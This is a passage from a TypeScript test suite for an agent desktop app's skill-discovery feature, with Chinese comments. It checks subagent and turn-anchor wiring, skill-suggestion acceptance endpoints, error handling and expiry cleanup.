    const attachments = (ctx as unknown as { huaanworkAttachments: Parameters<typeof attachAgentTools>[0] })
      .huaanworkAttachments
    attachAgentTools(attachments, SKILL_DISCOVERY_SESSION_ID, SKILL_DISCOVERY_TOOLS)
    try {
      await expect(getClusterTool.execute({}, discoveryExec)).rejects.toThrow('当前没有待归纳的模式簇')
    } finally {
      detachAgentTools(attachments, SKILL_DISCOVERY_SESSION_ID, SKILL_DISCOVERY_TOOLS)
    }

    await ctx.fiber.dispose()
    expect(registered.some((t) => t.name === SKILL_DISCOVERY_GET_CLUSTER_TOOL)).toBe(false)
    expect(registered.some((t) => t.name === SKILL_DISCOVERY_EMIT_CANDIDATE_TOOL)).toBe(false)
    expect(getSkillDiscoveryHost()).toBeUndefined()
  })
})

// ============================================================================
// Task 13B：createSkillDiscoveryHost 与 applyHuaanworkHost 的活跃子代理/锚点依赖装配
// ============================================================================

describe('active-child collaboration wiring (createSkillDiscoveryHost + applyHuaanworkHost)', () => {
  const WIRING_PROMPT =
    '请调用 @report-auditor 核查这份年度运营报告的附表与正文口径差异，汇总子代理发现后生成 Markdown 审查报告'

  function captureIndexRecords(): {
    recorded: ObservedTaskUnit[]
    stores: DiscoveryIndexStore[]
    loadDone: Promise<void>
  } {
    const originalCreateIndex = indexStoreModule.createDiscoveryIndexStore
    const recorded: ObservedTaskUnit[] = []
    const stores: DiscoveryIndexStore[] = []
    let resolveLoad: () => void = () => undefined
    const loadDone = new Promise<void>((resolve) => {
      resolveLoad = resolve
    })
    vi.spyOn(indexStoreModule, 'createDiscoveryIndexStore').mockImplementation((opts) => {
      const real = originalCreateIndex(opts)
      stores.push(real)
      return {
        ...real,
        async load(): Promise<void> {
          await real.load()
          resolveLoad()
        },
        record(draft: Omit<ObservedTaskUnit, 'id' | 'clusterId'>): ObservedTaskUnit {
          const unit = real.record(draft)
          recorded.push(unit)
          return unit
        },
      }
    })
    return { recorded, stores, loadDone }
  }

  function readDiskUnits(profileDir: string): ObservedTaskUnit[] {
    const file = join(profileDir, 'skill-discovery', 'observations.json')
    if (!existsSync(file)) return []
    return (JSON.parse(readFileSync(file, 'utf8')) as { units: ObservedTaskUnit[] }).units
  }

  test('createSkillDiscoveryHost forwards hasActiveChildRuns and currentTurnAnchorId into collector', async () => {
    const rootDir = mkdtempSync(join(tmpdir(), 'hw-sd-wire-host-'))
    tmpRoots.push(rootDir)
    const profileDir = join(rootDir, 'profile')
    const dshHome = join(rootDir, 'home')
    mkdirSync(profileDir, { recursive: true })
    mkdirSync(dshHome, { recursive: true })
    writeFileSync(
      join(profileDir, 'huaanwork-settings.json'),
      `${JSON.stringify(mergeSettings(emptySettings(), { skill_discovery_enabled: true }), null, 2)}\n`,
      'utf8',
    )

    const runs = createSubagentRunRegistry({ emit: () => undefined, activityFlushMs: 0 })
    const anchors = createTurnAnchorStore()
    const capture = captureIndexRecords()
    const deps: HostDeps = {
      profileDir,
      dshHome,
      scheduler: createTurnScheduler({ maxConcurrentTurns: () => 2, modelExists: () => true }),
      sessionRoots: new Map(),
      sessionToolAllow: new Map(),
      sessionModels: new Map(),
      attachments: emptyAttachments(),
      ownsChildRun: (id) => runs.ownsChild(id),
      hasActiveChildRuns: (rootId) =>
        runs.snapshot(rootId).runs.some((r) => r.phase !== 'completed' && r.phase !== 'failed' && r.phase !== 'stopped'),
      currentTurnAnchorId: (sessionId) => anchors.current(sessionId)?.clientMessageId,
      isUnattended: () => false,
      createAgent: makeFakeAgentBridge().createAgent,
      releaseSlot: () => undefined,
      readSettings: () => readHuaanworkSettingsSync(profileDir),
      writeDisclosureAcked: async () => undefined,
      readMetaSkillBody: () => 'meta',
      listExistingSkills: async () => [],
      resolveEndpointTier: () => 'remote',
      osObserverRuntime: makeFakeOsBridge().runtime,
      emit: () => undefined,
    }
    const host = createSkillDiscoveryHost(deps)
    activeHosts.push(host)
    await host.start()

    const root = 'facade-wire-root'
    const child = 'facade-wire-child'
    const anchorId = 'facade-wire-anchor'
    anchors.register({ sessionId: root, clientMessageId: anchorId, origin: 'advanced' })
    anchors.notePreStep(root, [{ role: 'user', id: anchorId, source: { kind: 'user' } }], new Date().toISOString())

    host.collector.onTurnStart({ sessionId: root, rawText: WIRING_PROMPT, turnAnchorId: anchorId })
    const runId = runs.begin({ parentSessionId: root, kind: 'legacy', label: '@report-auditor', clientMessageId: anchorId })
    runs.reserveChild(runId, child)
    registerChildSession(root, child)
    host.collector.handleTurnActivity({
      kind: 'tool/start', sessionId: child, toolName: 'glob', arguments: { pattern: '*.md' }, isChild: true, timestamp: Date.now(),
    })
    host.collector.handleTurnActivity({
      kind: 'turn/end', sessionId: root, reasonKind: 'completed', isChild: false, timestamp: Date.now(),
    })
    // 若 host.ts 未把 hasActiveChildRuns 传给 collector，这里会提前 record 1 条。
    expect(capture.recorded).toHaveLength(0)

    runs.settleResult(runId, { stopReason: 'completed' })
    forgetChildSession(child)
    anchors.notePreStep(
      root,
      [{ role: 'user', id: 'settle-facade', source: { kind: 'subagent-settled' } }],
      new Date().toISOString(),
    )
    host.collector.handleTurnActivity({
      kind: 'tool/start', sessionId: root, toolName: 'write', arguments: { file_path: 'report.md' }, isChild: false, timestamp: Date.now(),
    })
    host.collector.handleTurnActivity({
      kind: 'turn/end', sessionId: root, reasonKind: 'completed', isChild: false, timestamp: Date.now(),
    })

    expect(capture.recorded).toHaveLength(1)
    expect(capture.recorded[0]).toMatchObject({
      sessionId: root,
      turnAnchorId: anchorId,
      intentSummary: WIRING_PROMPT,
      hasChildSessions: true,
      contributingChildSessionIds: [child],
      toolBackbone: ['child:search', 'edit:.md'],
    })

    // currentTurnAnchorId 转发证明：无显式 onTurnStart 的自动建状态采用 store 当前锚点。
    anchors.notePreStep(
      'facade-auto-anchor-root',
      [{ role: 'user', id: 'facade-store-anchor-42', source: { kind: 'user' } }],
      new Date().toISOString(),
    )
    host.collector.handleTurnActivity({
      kind: 'tool/start', sessionId: 'facade-auto-anchor-root', toolName: 'read', arguments: { file_path: 'a.md' }, isChild: false, timestamp: Date.now(),
    })
    host.collector.handleTurnActivity({
      kind: 'turn/end', sessionId: 'facade-auto-anchor-root', reasonKind: 'completed', isChild: false, timestamp: Date.now(),
    })
    expect(capture.recorded).toHaveLength(2)
    expect(capture.recorded[1]!.turnAnchorId).toBe('facade-store-anchor-42')

    await capture.stores[0]!.flush()
    expect(readDiskUnits(profileDir)).toHaveLength(2)
  })

  test('applyHuaanworkHost wires ctx.huaanworkSubagentRuns non-terminal phases and ctx.huaanworkTurnAnchors', async () => {
    const rootDir = mkdtempSync(join(tmpdir(), 'hw-sd-wire-index-'))
    tmpRoots.push(rootDir)
    const profileDir = join(rootDir, 'profile')
    const dshHome = join(rootDir, 'home')
    mkdirSync(profileDir, { recursive: true })
    mkdirSync(dshHome, { recursive: true })
    writeFileSync(
      join(profileDir, 'huaanwork-settings.json'),
      `${JSON.stringify(mergeSettings(emptySettings(), { skill_discovery_enabled: true }), null, 2)}\n`,
      'utf8',
    )

    const capture = captureIndexRecords()
    const ctx = new Context()
    disposers.push(() => ctx.fiber.dispose())
    ctx.provide('webServer', { port: 0, register: () => () => {}, registerUpgrade: () => () => {} } as never)
    ctx.provide('desktopRuntime', { requestConfirmedRestart: async () => true } as never)
    await applyHuaanworkHost(ctx, {
      dshHome,
      profileDir,
      workspaceRoot: join(profileDir, 'workspace'),
      automationScheduler: { disabled: true },
    })

    await capture.loadDone
    const mounted = getSkillDiscoveryHost()
    expect(mounted).toBeDefined()
    expect(typeof ctx.huaanworkOnTurnActivity).toBe('function')
    const emitActivity = (event: Parameters<NonNullable<typeof ctx.huaanworkOnTurnActivity>>[0]): void => {
      ctx.huaanworkOnTurnActivity?.(event)
    }

    // 使用 apply 真实创建的 registry 与 anchor store，而非测试私有替身。
    const runs = ctx.huaanworkSubagentRuns
    const anchors = ctx.huaanworkTurnAnchors
    const root = 'apply-wire-root'
    const child = 'apply-wire-child'
    const anchorId = 'apply-wire-anchor'
    anchors.register({ sessionId: root, clientMessageId: anchorId, origin: 'advanced' })
    anchors.notePreStep(root, [{ role: 'user', id: anchorId, source: { kind: 'user' } }], new Date().toISOString())
    mounted!.collector.onTurnStart({ sessionId: root, rawText: WIRING_PROMPT, turnAnchorId: anchorId })

    const runId = runs.begin({ parentSessionId: root, kind: 'legacy', label: '@report-auditor', clientMessageId: anchorId })
    runs.reserveChild(runId, child)
    registerChildSession(root, child)
    runs.noteReasoning(child)
    expect(runs.get(runId)?.phase).toBe('reasoning')

    emitActivity({
      kind: 'tool/start', sessionId: child, toolName: 'glob', arguments: { pattern: 'notes/*.md' }, isChild: true, timestamp: Date.now(),
    })
    emitActivity({
      kind: 'turn/end', sessionId: root, reasonKind: 'completed', isChild: false, timestamp: Date.now(),
    })
    // index.ts 未接 hasActiveChildRuns 时此处会提前提交 fragment 1。
    expect(capture.recorded).toHaveLength(0)

    emitActivity({
      kind: 'tool/start', sessionId: child, toolName: 'read', arguments: { file_path: 'notes/n1.md' }, isChild: true, timestamp: Date.now(),
    })
    runs.settleResult(runId, { stopReason: 'completed' })
    expect(runs.get(runId)?.phase).toBe('completed')
    forgetChildSession(child)
    anchors.notePreStep(
      root,
      [{ role: 'user', id: 'apply-settle-notice', source: { kind: 'subagent-settled' } }],
      new Date().toISOString(),
    )
    emitActivity({
      kind: 'tool/start', sessionId: root, toolName: 'write', arguments: { file_path: 'final-report.md' }, isChild: false, timestamp: Date.now(),
    })
    emitActivity({
      kind: 'turn/end', sessionId: root, reasonKind: 'completed', isChild: false, timestamp: Date.now(),
    })

    expect(capture.recorded).toHaveLength(1)
    expect(capture.recorded[0]).toMatchObject({
      sessionId: root,
      turnAnchorId: anchorId,
      intentSummary: WIRING_PROMPT,
      hasChildSessions: true,
      contributingChildSessionIds: [child],
      toolBackbone: ['child:search', 'child:read:.md', 'edit:.md'],
    })

    // index.ts 未接 currentTurnAnchorId 时，自动建状态会使用随机 turn-uuid 而非 store 锚点。
    const autoRoot = 'apply-auto-anchor-root'
    anchors.notePreStep(
      autoRoot,
      [{ role: 'user', id: 'apply-store-anchor-77', source: { kind: 'user' } }],
      new Date().toISOString(),
    )
    emitActivity({
      kind: 'tool/start', sessionId: autoRoot, toolName: 'read', arguments: { file_path: 'auto.md' }, isChild: false, timestamp: Date.now(),
    })
    emitActivity({
      kind: 'turn/end', sessionId: autoRoot, reasonKind: 'completed', isChild: false, timestamp: Date.now(),
    })
    expect(capture.recorded).toHaveLength(2)
    expect(capture.recorded[1]!.turnAnchorId).toBe('apply-store-anchor-77')

    await capture.stores[0]!.flush()
    expect(readDiskUnits(profileDir)).toHaveLength(2)
  })
})

describe('校准修复回归(E3/E9/E10/E15)', () => {
  test('E3: 运行中改模型面(active_model_id)以 preempt 取消在途槽且不写持久冷却', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    await seedThreeSessionObservations(h, 'cluster-model-preempt')
    await h.host.start()
    await vi.waitFor(() => expect(h.agentBridge.followupSpy).toHaveBeenCalledTimes(1), { timeout: 2_000 })

    const res = await callHttp(h, 'PUT', '/huaanwork/settings', { active_model_id: LAN_MODEL.id })
    expect(res.status).toBe(200)
    // 模型面变更走 preempt(非 disabled):立即取消在途槽。
    expect(h.agentBridge.cancelSpy).toHaveBeenCalledWith({ kind: 'hook', reason: 'skill-discovery-preempt' })
    await vi.waitFor(() => expect(h.releaseSlotSpy).toHaveBeenCalledWith(SKILL_DISCOVERY_SESSION_ID), { timeout: 2_000 })
    // 不变量 4:preempt 绝不写持久冷却(变异误用 disabled 或落冷却 → 红)。
    expect(readStateJson(h.profileDir)['cooldowns']).toEqual({})
  })

  test('E9: emitChanged 内部兜底 catch,广播回调抛错仅 console.warn 不产生 unhandledRejection', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const c = h.host.collector
    const t0 = Date.now()
    c.onTurnStart({ sessionId: 'e9-root', rawText: '请把这份季度报告里的三张附表合并成一张汇总表并保存为 Markdown 文件' })
    c.handleTurnActivity({ kind: 'tool/start', sessionId: 'e9-root', toolName: 'read', arguments: { file_path: 'a.md' }, isChild: false, timestamp: t0 })
    c.handleTurnActivity({ kind: 'tool/start', sessionId: 'e9-root', toolName: 'edit', arguments: { file_path: 'b.md' }, isChild: false, timestamp: t0 + 10 })
    c.handleTurnActivity({ kind: 'turn/end', sessionId: 'e9-root', reasonKind: 'completed', isChild: false, timestamp: t0 + 20 })

    const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => undefined)
    const unhandled: unknown[] = []
    const onUnhandled = (reason: unknown): void => { unhandled.push(reason) }
    process.on('unhandledRejection', onUnhandled)
    try {
      // onSessionRemoved 只在真删到轨迹或候选时才广播(collector 的 removedUnits/removedSuggestions 门)。
      // 关闭开关下不落轨迹,故必须播一条归属该会话的暂存候选,让 reconcileSessionRemoval 真删到它,
      // 才能走到 onSuggestionsChanged → void emitChanged() 这条被保护的广播路径。
      await h.store.putProposal(makeRecord(randomUUID(), {
        sourceSessionId: 'e9-root',
        contributingSessionIds: ['e9-root'],
      }))
      // 广播回调抛错:经 onSessionRemoved → onSuggestionsChanged → void emitChanged() 触发。
      h.defaultEmit.mockImplementation(() => { throw new Error('emit boom') })
      await c.onSessionRemoved('e9-root')
      await new Promise((resolve) => setTimeout(resolve, 50))
      expect(h.defaultEmit).toHaveBeenCalled()
      expect(warnSpy).toHaveBeenCalled()
      expect(unhandled).toEqual([])
    } finally {
      process.off('unhandledRejection', onUnhandled)
      warnSpy.mockRestore()
    }
  })

  test('E10: 正式技能落盘后删暂存失败(EACCES)仍返回 ok:true,凭证可幂等重放', async () => {
    if (process.platform === 'win32') return // Windows 无 POSIX 权限位,无法构造 EACCES。
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const sid = randomUUID()
    await h.store.putProposal(makeRecord(sid))
    const itemsDir = join(h.profileDir, 'skill-suggestions', 'items')
    const warnSpy = vi.spyOn(console, 'warn').mockImplementation(() => undefined)
    try {
      // items 目录只读:unlink 暂存卡失败(EACCES),但 skills/ 与本地状态仍可写。
      chmodSync(itemsDir, 0o555)
      const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: sid })
      expect(res.status).toBe(200)
      expect(res.body['ok']).toBe(true)
      expect(existsSync(join(h.profileDir, 'skills', 'sd-weekly-digest', 'SKILL.md'))).toBe(true)
      expect(warnSpy).toHaveBeenCalled()
      // 删暂存失败 → 暂存卡仍在磁盘(变异删 try/catch → EACCES 上抛 500 → 红)。
      expect(existsSync(itemPath(h.profileDir, sid))).toBe(true)
    } finally {
      chmodSync(itemsDir, 0o755)
      warnSpy.mockRestore()
    }
    // 恢复权限后重试:凭证命中 alreadyCommitted,并清掉残留暂存卡。
    const retry = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', { suggestionId: sid })
    expect(retry.body['ok']).toBe(true)
    expect(retry.body['alreadyCommitted']).toBe(true)
    expect(existsSync(itemPath(h.profileDir, sid))).toBe(false)
  })

  test('E15: accept 改正文+省略 description 用 proposal 补齐合并落盘,不抛 TypeError', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const sid = randomUUID()
    await h.store.putProposal(makeRecord(sid))
    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', {
      suggestionId: sid,
      override: { name: 'sd-weekly-digest', content: '用户改正后的全新正文内容' },
    })
    expect(res.status).toBe(200)
    expect(res.body['ok']).toBe(true)
    const skillMd = readFileSync(join(h.profileDir, 'skills', 'sd-weekly-digest', 'SKILL.md'), 'utf8')
    expect(skillMd).toContain('用户改正后的全新正文内容')
    // description 省略 → 用 proposal 原值补齐(变异直接透传 undefined → skills-host trim TypeError → 红)。
    expect(skillMd).toContain('汇总每周工作进展并输出 Markdown 摘要')
  })

  test('R1: accept 仅传 { name } 省略 content 与 description 返回 200 并合并 proposal 落盘', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: false } })
    const sid = randomUUID()
    const record = makeRecord(sid)
    await h.store.putProposal(record)
    const res = await callHttp(h, 'POST', '/huaanwork/skill-suggestion/accept', {
      suggestionId: sid,
      override: { name: 'renamed-only' },
    })
    expect(res.status).toBe(200)
    expect(res.body['ok']).toBe(true)
    expect(res.body['name']).toBe('renamed-only')
    const skillMd = readFileSync(join(h.profileDir, 'skills', 'renamed-only', 'SKILL.md'), 'utf8')
    expect(skillMd).toContain(record.proposal.description)
    expect(skillMd).toContain(record.proposal.body.trim())
  })

  test('K3-I1 host.start() 订阅 subscribeOsStatus：异步翻转触发 skill-suggestion/changed，dispose（含同步重入）干净退订', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    await h.host.start()
    expect(h.os.subscribeStatusSpy).toHaveBeenCalledTimes(1)
    expect(h.os.activeStatusListenerCount()).toBe(1)
    expect(eventsOfType(h.defaultEmit, 'skill-suggestion/changed')).toHaveLength(0)

    h.os.pushStatus({ platform: 'darwin', state: 'active' })
    await vi.waitFor(() => {
      expect(eventsOfType(h.defaultEmit, 'skill-suggestion/changed')).toHaveLength(1)
    })

    await h.host.dispose()
    expect(h.os.unsubscribeStatusSpy).toHaveBeenCalledTimes(1)
    expect(h.os.activeStatusListenerCount()).toBe(0)

    // 订阅期同步重入 dispose() 守卫。
    const h2 = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    const origSubscribeStatus = h2.os.subscribeStatusSpy.getMockImplementation() as (
      listener: (status: OsObserverStatus) => void,
    ) => () => void
    h2.os.subscribeStatusSpy.mockImplementation((listener: (status: OsObserverStatus) => void) => {
      const unsubscribe = origSubscribeStatus(listener)
      void h2.host.dispose()
      return unsubscribe
    })
    await expect(h2.host.start()).resolves.toBeUndefined()
    await h2.host.dispose()
    expect(h2.os.unsubscribeStatusSpy).toHaveBeenCalledTimes(1)
    expect(h2.os.activeStatusListenerCount()).toBe(0)
    expect(h2.os.syncSpy).not.toHaveBeenCalled()
  })

  test('K3-I2 host.dispose() 有界等待在途 onSessionRemoved 完成后再退场，磁盘零残余候选', async () => {
    const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
    const sid = 'sess-dispose-drain'
    const itemId = randomUUID()
    await h.store.putProposal({
      ...makeRecord(itemId),
      sourceSessionId: sid,
      contributingSessionIds: [sid],
    })
    const realReconcile = suggestionStoreModule.createSkillSuggestionStore
    const entered = deferredVoid()
    const gate = deferredVoid()
    const spy = vi.spyOn(suggestionStoreModule, 'createSkillSuggestionStore').mockImplementation((opts) => {
      const store = realReconcile(opts)
      return {
        ...store,
        async reconcileSessionRemoval(target: string) {
          entered.resolve()
          await gate.promise
          return store.reconcileSessionRemoval(target)
        },
      }
    })
    try {
      const h2 = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
      await h2.store.putProposal({
        ...makeRecord(itemId),
        sourceSessionId: sid,
        contributingSessionIds: [sid],
      })
      const removePromise = h2.host.collector.onSessionRemoved(sid)
      await entered.promise
      let disposedDone = false
      const disposePromise = h2.host.dispose().then(() => { disposedDone = true })
      await Promise.resolve()
      expect(disposedDone).toBe(false)
      gate.resolve()
      await Promise.all([removePromise, disposePromise])
      expect(existsSync(itemPath(h2.profileDir, itemId))).toBe(false)
    } finally {
      spy.mockRestore()
    }
  })

  test('K3-M3 不重启场景推进时钟超过 30 天，Host 每日维护任务物理删除过期候选并保留未过期候选，dispose 后停止触发', async () => {
    vi.useFakeTimers({ toFake: ['setInterval', 'clearInterval', 'Date'] })
    vi.setSystemTime(new Date('2026-01-01T00:00:00.000Z'))
    try {
      const h = await makeHarness({ settingsPatch: { skill_discovery_enabled: true } })
      await h.host.start()

      const expiredId = randomUUID()
      const freshId = randomUUID()
      const day0 = Date.now()
      await h.store.putProposal({
        ...makeRecord(expiredId),
        createdAt: new Date(day0).toISOString(),
        expiresAt: new Date(day0 + 30 * DAY_MS).toISOString(),
      })

      await vi.advanceTimersByTimeAsync(25 * DAY_MS)
      await new Promise<void>((resolve) => { setTimeout(resolve, 20) })
      expect(existsSync(itemPath(h.profileDir, expiredId))).toBe(true)

      const day25 = Date.now()
      await h.store.putProposal({
        ...makeRecord(freshId),
        createdAt: new Date(day25).toISOString(),
        expiresAt: new Date(day25 + 30 * DAY_MS).toISOString(),
      })

      // 推进至 Day 31（不重启，仅依赖每日维护定时器）。
      await vi.advanceTimersByTimeAsync(6 * DAY_MS)
      await vi.waitFor(() => {
        expect(existsSync(itemPath(h.profileDir, expiredId))).toBe(false)
      })
      expect(existsSync(itemPath(h.profileDir, freshId))).toBe(true)

      // dispose 后停止每日维护清理，再推进 30 天仍保留文件。
      await h.host.dispose()
      await vi.advanceTimersByTimeAsync(30 * DAY_MS)
      await new Promise<void>((resolve) => { setTimeout(resolve, 20) })
      expect(existsSync(itemPath(h.profileDir, freshId))).toBe(true)
    } finally {
      vi.useRealTimers()
    }
  })
})
